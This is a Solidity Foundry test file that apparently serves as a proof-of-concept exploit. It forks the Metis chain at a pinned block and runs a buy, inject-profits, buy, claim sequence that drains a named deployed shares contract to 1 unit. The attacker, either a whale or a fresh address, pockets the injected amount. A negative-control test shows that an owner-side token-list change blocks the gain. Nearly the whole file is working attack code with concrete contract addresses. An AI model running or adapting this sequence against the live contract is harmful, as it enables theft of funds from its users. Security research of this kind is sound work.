// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
}
interface IERC20Like {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}
interface IFASP {
    function buyShares(address sharesSubject, uint256 amount) external payable;
    function injectProfits(address profitsSubject, address[] calldata sharesSubjects, uint256[] calldata profitsAmounts) external;
    function claimProfits(address player, address sharesSubject, address profitsSubject) external;
    function getUnrealizedProfitsOf(address player, address sharesSubject, address profitsSubject) external view returns (uint256);
    function getBuyPrice(address sharesSubject, uint256 amount) external view returns (uint256);
    function getBuyPriceAfterFee(address sharesSubject, uint256 amount) external view returns (uint256);
    function sharesSupply(address) external view returns (uint256);
    function sharesBalance(address, address) external view returns (uint256);
    function getProfitsTokenList() external view returns (address[] memory);
    function updateAutoRealizeProfitsTokenList(address[] calldata newList) external;
    function denominatorOfPrice() external view returns (uint256);
    function owner() external view returns (address);
}

contract FreshExploitTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant FASP = 0x55Bfdeafb30B54eeEa5783189df5F74268753007;
    address constant METIS_NATIVE_ERC20 = 0xDeadDeAddeAddEAddeadDEaDDEAdDeaDDeAD0000;
    address constant WHALE = 0xECf01D16C9E86F61417127692f190239F20b5065;
    address constant FRESH = 0x00000000000000000000000000000000000B0b01;
    uint256 constant PIN = 23593683;

    event log_named_uint(string key, uint256 val);

    function setUp() public {
        vm.createSelectFork("https://andromeda.metis.io/?owner=1088", PIN);
    }

    function _run(address attacker) internal returns (uint256 gas0, uint256 gas1, uint256 gas2, uint256 gas3, uint256 A, uint256 cost2) {
        address[] memory subjects = new address[](1);
        subjects[0] = attacker;
        uint256[] memory amounts = new uint256[](1);
        A = FASP.balance - 1;
        amounts[0] = A;
        vm.startPrank(attacker);
        uint256 g = gasleft();
        IFASP(FASP).buyShares(attacker, 1);
        gas0 = g - gasleft();
        g = gasleft();
        IERC20Like(METIS_NATIVE_ERC20).approve(FASP, type(uint256).max);
        IFASP(FASP).injectProfits(METIS_NATIVE_ERC20, subjects, amounts);
        gas1 = g - gasleft();
        cost2 = IFASP(FASP).getBuyPriceAfterFee(attacker, 1);
        g = gasleft();
        IFASP(FASP).buyShares{value: cost2}(attacker, 1);
        gas2 = g - gasleft();
        g = gasleft();
        IFASP(FASP).claimProfits(attacker, attacker, METIS_NATIVE_ERC20);
        gas3 = g - gasleft();
        vm.stopPrank();
    }

    function testFreshExploit_Whale() public {
        uint256 faspBefore = FASP.balance;
        uint256 deadFaspBefore = IERC20Like(METIS_NATIVE_ERC20).balanceOf(FASP);
        uint256 deadWhaleBefore = IERC20Like(METIS_NATIVE_ERC20).balanceOf(WHALE);
        uint256 nativeWhaleBefore = WHALE.balance;
        emit log_named_uint("pin", PIN);
        emit log_named_uint("faspNativeBefore", faspBefore);
        emit log_named_uint("fasp0xDeadBefore", deadFaspBefore);
        emit log_named_uint("denominator", IFASP(FASP).denominatorOfPrice());
        emit log_named_uint("whaleNativeBefore", nativeWhaleBefore);
        emit log_named_uint("whale0xDeadBefore", deadWhaleBefore);

        (uint256 g0,uint256 g1,uint256 g2,uint256 g3,uint256 A,uint256 cost2)=_run(WHALE);
        emit log_named_uint("A_injected", A);
        emit log_named_uint("price2", IFASP(FASP).getBuyPrice(WHALE,1));
        emit log_named_uint("cost2", cost2);
        emit log_named_uint("supplyAfter", IFASP(FASP).sharesSupply(WHALE));
        emit log_named_uint("balanceAfter", IFASP(FASP).sharesBalance(WHALE,WHALE));
        emit log_named_uint("whale0xDeadAfter", IERC20Like(METIS_NATIVE_ERC20).balanceOf(WHALE));
        emit log_named_uint("fasp0xDeadAfter", IERC20Like(METIS_NATIVE_ERC20).balanceOf(FASP));
        emit log_named_uint("faspNativeAfter", FASP.balance);
        emit log_named_uint("whaleNativeAfter", WHALE.balance);
        emit log_named_uint("gas_buy1", g0);
        emit log_named_uint("gas_approve_inject", g1);
        emit log_named_uint("gas_buy2", g2);
        emit log_named_uint("gas_claim", g3);
        emit log_named_uint("gas_total_4calls", g0+g1+g2+g3);
        require(IERC20Like(METIS_NATIVE_ERC20).balanceOf(FASP) == 1, "FASP 0xDead not drained to 1");
        require(IERC20Like(METIS_NATIVE_ERC20).balanceOf(WHALE) == deadWhaleBefore + A, "whale net 0xDead gain != A");
    }

    function testFreshExploit_FreshAddress() public {
        // Simulate a fresh EOA that at the pin holds A of the native ledger (0xDead storage) plus gas for buy fees.
        uint256 A = FASP.balance - 1;
        vm.prank(WHALE);
        IERC20Like(METIS_NATIVE_ERC20).transfer(FRESH, A);
        vm.deal(FRESH, 0.01 ether);
        uint256 deadStart = IERC20Like(METIS_NATIVE_ERC20).balanceOf(FRESH);
        uint256 natStart = FRESH.balance;
        (uint256 g0,uint256 g1,uint256 g2,uint256 g3,,uint256 cost2)=_run(FRESH);
        uint256 deadEnd = IERC20Like(METIS_NATIVE_ERC20).balanceOf(FRESH);
        uint256 natEnd = FRESH.balance;
        emit log_named_uint("fresh_dead_start", deadStart);
        emit log_named_uint("fresh_dead_end", deadEnd);
        emit log_named_uint("fresh_dead_delta", deadEnd - deadStart);
        emit log_named_uint("fresh_native_delta", natStart > natEnd ? natStart - natEnd : natEnd - natStart);
        emit log_named_uint("fresh_cost2", cost2);
        emit log_named_uint("fresh_gas_total", g0+g1+g2+g3);
        require(deadEnd == deadStart + A, "fresh net 0xDead gain != A");
        require(natStart - natEnd == 6_375_000_000_000_000, "fresh net native cost != 6.375e15");
        require(IERC20Like(METIS_NATIVE_ERC20).balanceOf(FASP) == 1, "FASP not drained");
    }

    function testNegativeControl_0xDeadInAutoList() public {
        // Owner adds 0xDead to auto-realize list; exploit should return only A (not 2A), net loss = buy cost.
        address[] memory list = IFASP(FASP).getProfitsTokenList();
        address[] memory newList = new address[](list.length + 1);
        for (uint256 i; i < list.length; i++) newList[i] = list[i];
        newList[list.length] = METIS_NATIVE_ERC20;
        address owner = IFASP(FASP).owner();
        vm.prank(owner);
        IFASP(FASP).updateAutoRealizeProfitsTokenList(newList);

        uint256 deadWhaleBefore = IERC20Like(METIS_NATIVE_ERC20).balanceOf(WHALE);
        uint256 nativeWhaleBefore = WHALE.balance;
        uint256 deadFaspBefore = IERC20Like(METIS_NATIVE_ERC20).balanceOf(FASP);
        (uint256 g0,uint256 g1,uint256 g2,uint256 g3,uint256 A,uint256 cost2)=_run(WHALE);
        uint256 deadWhaleAfter = IERC20Like(METIS_NATIVE_ERC20).balanceOf(WHALE);
        uint256 nativeWhaleAfter = WHALE.balance;
        emit log_named_uint("neg_A", A);
        emit log_named_uint("neg_deadWhaleBefore", deadWhaleBefore);
        emit log_named_uint("neg_deadWhaleAfter", deadWhaleAfter);
        emit log_named_uint("neg_deadDelta", deadWhaleAfter - deadWhaleBefore);
        emit log_named_uint("neg_nativeDeltaCost", nativeWhaleBefore - nativeWhaleAfter);
        emit log_named_uint("neg_fasp0xDeadBefore", deadFaspBefore);
        emit log_named_uint("neg_fasp0xDeadAfter", IERC20Like(METIS_NATIVE_ERC20).balanceOf(FASP));
        emit log_named_uint("neg_gas_total", g0+g1+g2+g3);
        // Net 0xDead gain is 0 (A injected, A returned), and native loses 6.375e15 buy cost.
        require(deadWhaleAfter == deadWhaleBefore, "with 0xDead listed, net token gain should be 0");
        require(nativeWhaleBefore - nativeWhaleAfter == 6_375_000_000_000_000, "native loss should be buy cost");
    }
}
